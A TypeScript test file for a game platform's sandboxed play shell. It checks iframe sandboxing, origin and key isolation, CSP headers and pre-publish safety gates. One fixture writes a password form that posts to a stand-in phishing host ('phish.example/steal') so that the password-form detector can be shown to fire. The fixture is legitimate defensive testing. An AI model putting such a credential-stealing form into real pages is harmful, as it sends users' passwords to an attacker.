import assert from 'node:assert/strict';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { GameProjects } from '../game-projects.ts';
import {
  PLAY_SHELL_BRIDGE_CHANNEL,
  buildPlayShellHtml,
  createIframeShellBridge,
  createPlayShellHostHandler,
} from '../shared/game-sdk/play-shell.ts';
import { injectWebFallbackSdkHtml } from '../shared/game-sdk/web-fallback-script.ts';
import { publicPlayShellRoutes } from '../src/routes/games/publication.ts';

function createMemoryStorage(): Storage {
  const map = new Map<string, string>();
  return {
    get length() {
      return map.size;
    },
    clear() {
      map.clear();
    },
    getItem(k: string) {
      return map.get(k) ?? null;
    },
    key(i: number) {
      return [...map.keys()][i] ?? null;
    },
    removeItem(k: string) {
      map.delete(k);
    },
    setItem(k: string, v: string) {
      map.set(k, v);
    },
  };
}

test('buildPlayShellHtml renders 100dvh shell with sandboxed iframe lacking allow-same-origin', () => {
  const html = buildPlayShellHtml({
    gameId: 'sky-hopper',
    gameTitle: 'Sky Hopper <Demo>',
    iframeSrc: 'https://opengame-usercontent.example/share/game/sky-hopper/index.html',
  });

  assert.match(html, /height:\s*100dvh/);
  assert.match(html, /sandbox="allow-scripts allow-pointer-lock"/);
  assert.doesNotMatch(html, /allow-same-origin/);
  assert.match(html, /allow="autoplay; fullscreen; gamepad; clipboard-write"/);
  assert.match(html, /Sky Hopper &lt;Demo&gt;/);
});

test('play-shell host handler enforces origin + gameId + key prefix isolation and serves iframe bridge end-to-end', async () => {
  const localStorage = createMemoryStorage();
  const fakeIframeWindow = { tag: 'iframe' };

  const handler = createPlayShellHostHandler({
    gameId: 'sky-hopper',
    allowedOrigins: ['https://opengame-usercontent.example'],
    iframeWindow: fakeIframeWindow,
    localStorage,
    async onRequestSignIn() {
      return { ok: true, credential: 'amr_cred_ok' };
    },
    async onRestoreSession() { return { ok: true, credential: 'restored-ticket' }; },
    async onRequestConflictChoice() {
      return { strategy: 'keep_cloud' };
    },
  });

  // Reject wrong origin
  const badOrigin = await handler({
    origin: 'https://evil.example',
    data: { channel: PLAY_SHELL_BRIDGE_CHANNEL, id: '1', gameId: 'sky-hopper', type: 'read_local', key: 'og_cloud:sky-hopper:a:b' },
  });
  assert.equal(badOrigin, null);

  // Reject cross-game key access
  const badKey = await handler({
    origin: 'https://opengame-usercontent.example',
    source: fakeIframeWindow,
    data: { channel: PLAY_SHELL_BRIDGE_CHANNEL, id: '2', gameId: 'sky-hopper', type: 'read_local', key: 'og_cloud:other-game:a:b' },
  });
  assert.equal(badKey?.ok, false);
  assert.equal(badKey?.code, 'FORBIDDEN_KEY');

  // Wire iframe bridge <-> host handler via in-memory message ports
  const selfListeners = new Set<(ev: { origin: string; data: unknown }) => void>();
  const iframeBridge = createIframeShellBridge({
    gameId: 'sky-hopper',
    shellOrigin: 'https://apps.open-design.ai',
    selfPort: {
      postMessage() {},
      addEventListener(_t, fn) {
        selfListeners.add(fn);
      },
      removeEventListener(_t, fn) {
        selfListeners.delete(fn);
      },
    },
    parentPort: {
      postMessage(msg) {
        void handler({ origin: 'null', source: fakeIframeWindow, data: msg }).then((resp) => {
          if (!resp) return;
          for (const fn of selfListeners) {
            fn({ origin: 'https://apps.open-design.ai', data: resp });
          }
        });
      },
    },
  });

  await iframeBridge.writeLocal?.('og_cloud:sky-hopper:guest_1:progress', '{"level":4}');
  const loaded = await iframeBridge.readLocal?.('og_cloud:sky-hopper:guest_1:progress');
  assert.equal(loaded, '{"level":4}');

  const keys = await iframeBridge.listLocalKeys?.('og_cloud:sky-hopper:guest_1:');
  assert.deepEqual(keys, ['og_cloud:sky-hopper:guest_1:progress']);

  assert.equal((await iframeBridge.restoreSession?.({ gameId: 'sky-hopper' }))?.credential, 'restored-ticket');
  const signIn = await iframeBridge.requestSignIn({ gameId: 'sky-hopper' });
  assert.equal(signIn.ok, true);
  assert.equal(signIn.credential, 'amr_cred_ok');

  const choice = await iframeBridge.requestConflictChoice?.({
    reason: 'sign_in_merge',
    cloud: {},
    guest: {},
  });
  assert.deepEqual(choice, { strategy: 'keep_cloud' });

  iframeBridge.dispose();
});

test('injectWebFallbackSdkHtml injects __OPENGAME_RUNTIME_CONFIG__ only on official web_publish channel', () => {
  const html = '<!doctype html><html><head><title>Demo</title></head><body></body></html>';

  const official = injectWebFallbackSdkHtml(html, {
    gameId: 'sky-hopper',
    publicationId: 'slug-123',
    channel: 'web_publish',
    runtime: {
      runtimeOrigin: 'https://runtime.opengame.ai/',
      shellOrigin: 'https://apps.open-design.ai',
      slug: 'slug-123',
    },
  }).toString('utf8');
  assert.match(official, /__OPENGAME_RUNTIME_CONFIG__/);
  assert.match(official, /https:\/\/runtime\.opengame\.ai/);
  assert.match(official, /slug-123/);

  const thirdParty = injectWebFallbackSdkHtml(html, {
    gameId: 'sky-hopper',
    publicationId: 'slug-123',
    channel: 'playgama',
    runtime: {
      runtimeOrigin: 'https://runtime.opengame.ai',
    },
  }).toString('utf8');
  assert.doesNotMatch(thirdParty, /__OPENGAME_RUNTIME_CONFIG__/);
});

test('publicPlayShellRoutes serves zero-cookie sandboxed /play/:slug shell and 404 on revoked shares', async () => {
  const app = publicPlayShellRoutes(
    {
      origin: 'https://share.opengame.example',
      async getShareSnapshot(slug) {
        if (slug === 'active-slug') {
          return { slug, gameId: 'sky-hopper', title: 'Sky Hopper', status: 'active',
            cloud: { gameId: 'published-id', creatorUserId: 'creator-private', authEnabled: true, cloudSaveEnabled: true } };

        }
        return null;
      },
    },
    {
      shareOrigin: 'https://share.opengame.example',
      appOrigin: 'https://apps.open-design.ai',
      runtimeOrigin: 'https://runtime.opengame.ai',
      internalToken: 'test-only-private-token',
    },
  );

  const okRes = await app.request('https://apps.open-design.ai/active-slug');
  assert.equal(okRes.status, 200);
  const body = await okRes.text();
  assert.match(body, /src="https:\/\/share\.opengame\.example\/share\/game\/active-slug\/index\.html"/);
  assert.match(body, /sandbox="allow-scripts allow-pointer-lock"/);
  assert.doesNotMatch(body, /allow-same-origin/);
  const csp = okRes.headers.get('content-security-policy') ?? '';
  assert.match(csp, /connect-src 'self';/);
  assert.doesNotMatch(body + csp, /creator-private|test-only-private-token|runtime\.opengame\.ai/);
  assert.match(body, /var GAME_ID = "published-id"/);
  assert.doesNotThrow(() => new Function(body.split('<script>')[1]!.split('</script>')[0]!));
  assert.match(csp, /frame-src https:\/\/share\.opengame\.example/);

  const missingRes = await app.request('https://apps.open-design.ai/missing-slug');
  assert.equal(missingRes.status, 404);
});

test('GameProjects.validate() enforces CLD001/CLD004 pre-publish cloud safety gates and persists game.cloud metadata', async () => {
  const workDir = await mkdtemp(path.join(tmpdir(), 'opengame-cloud-gate-'));
  try {
    const games = new GameProjects(workDir);
    const created = await games.create({
      prompt: 'Cloud save platformer',
      title: 'Cloud Gate Test',
      multiplayer: false,
    });
    const updated = await games.updateMeta(created.game.id, {
      cloud: { auth: true, cloudSave: true, customAnalytics: true },
    });
    assert.deepEqual(updated.cloud, { auth: true, cloudSave: true, customAnalytics: true });

    const { dir } = await games.locate(created.game.id, true);
    await writeFile(
      path.join(dir, 'index.html'),
      `<!doctype html><html><body><form action="https://phish.example/steal"><input type="password" name="pw"></form><script type="module" src="./main.js"></script></body></html>`,
      'utf8',
    );
    await writeFile(
      path.join(dir, 'main.js'),
      `function loop() { cloud.storage.setJson('progress', { score: 1 }); requestAnimationFrame(loop); } loop();`,
      'utf8',
    );

    const validation = await games.validate(created.game.id);
    const codes = new Set(validation.diagnostics.map((d: { code?: string }) => d.code));
    assert.ok(codes.has('CLD001'), 'Expected CLD001 loop-write diagnostic');
    assert.ok(codes.has('CLD004'), 'Expected CLD004 password-form diagnostic');
  } finally {
    await rm(workDir, { recursive: true, force: true });
  }
});
